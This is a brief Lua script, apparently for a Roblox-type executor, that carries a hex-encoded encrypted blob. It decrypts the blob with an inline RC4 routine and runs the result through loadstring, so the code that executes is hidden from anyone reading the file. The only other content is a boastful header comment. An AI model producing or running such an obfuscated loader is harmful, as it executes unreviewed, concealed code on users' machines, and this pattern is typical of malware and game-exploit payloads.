--[[ ⚓ El Capitan on top ]]
local k="800f37e552f798d4d0e56f27acbd179521d847d0fe608559357ff022253feb57"
local d="26cf4c3e8574f40b70115eaaeddfd8bdbf7e612799d66488d57ca227c6e51c1ed302fb87784276ce0634595756d2981d50aa48f82b57c9f453c9edefb8a0323dae073c216d7c17d25d550f66714dddc9b464aa7b3175a58c7904a1f822cec739b1138c02a63b92111015973aae2b74b74496c8a1c489570eeccb25a73eaae991121022b0f3fee317afc83926fdb2a3a44b936540b414ffbbcec02ea6f04d8a1e2529c0eb0da639c3446f632ef5c2360bcf0b3abfdfc0ca74730ec6aadcea6f869f77e3f9714203715aa6f0a0fa0be6d18b55ac0a9054d33209cbe9fd91d8dec03a7db09c703420024980e06acdf27191cd0fd3dabe76660ecc6ea3ec3523c6826b8860842370e256f72728ac39b74b69e8156e39db42f5ee9e339d63d7d39af6cd78"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
